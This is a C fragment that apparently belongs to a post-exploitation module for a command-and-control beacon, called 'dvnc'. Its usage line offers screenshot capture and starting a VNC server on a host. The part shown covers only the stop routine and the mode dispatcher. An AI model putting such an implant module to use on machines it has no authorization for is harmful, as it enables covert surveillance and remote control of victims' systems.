    long fd = syscall3(SYS_openat, AT_FDCWD, (long)DVNC_PID_FILE, 0);
    long n;
    int pid = 0;

    if (fd < 0)
    {
        BeaconPrintf(CALLBACK_OUTPUT, "[dvnc] no active vnc server (%s missing)\n", DVNC_PID_FILE);
        return;
    }
    n = syscall3(SYS_read, fd, (long)buffer, (long)sizeof(buffer) - 1);
    syscall1(SYS_close, fd);
    if (n <= 0)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] pid file empty\n");
        return;
    }
    buffer[n] = '\0';
    for (int i = 0; i < (int)n; i++)
    {
        if (buffer[i] < '0' || buffer[i] > '9')
            break;
        pid = pid * 10 + (buffer[i] - '0');
    }
    if (pid <= 0)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] pid file corrupt\n");
        return;
    }
    if (syscall2(SYS_kill, pid, 15) != 0)
    {
        BeaconPrintf(CALLBACK_OUTPUT, "[dvnc] server %d already gone\n", pid);
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[dvnc] stop signalled (pid %d)\n", pid);
}

void go(char *args, int alen)
{
    char tokens[8][48];
    int token_count = 0;

    (void)alen;
    resolve_libc();
    parse_tokens(args, tokens, &token_count);
    if (token_count == 0)
    {
        BeaconPrintf(CALLBACK_OUTPUT, "[dvnc] usage: snap [scale] [:display] | serve [port] [view|full] | stop\n");
        return;
    }
    if (tokens[0][0] == 's' && tokens[0][1] == 't')
    {
        go_stop();
        return;
    }
    if (tokens[0][0] == 's' && tokens[0][1] == 'n')
    {
        go_snap(args);
        return;
    }
    if (tokens[0][0] == 's' && tokens[0][1] == 'e')
    {
        go_serve(args);
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[dvnc] unknown mode '%s' (snap|serve|stop)\n", tokens[0]);
}
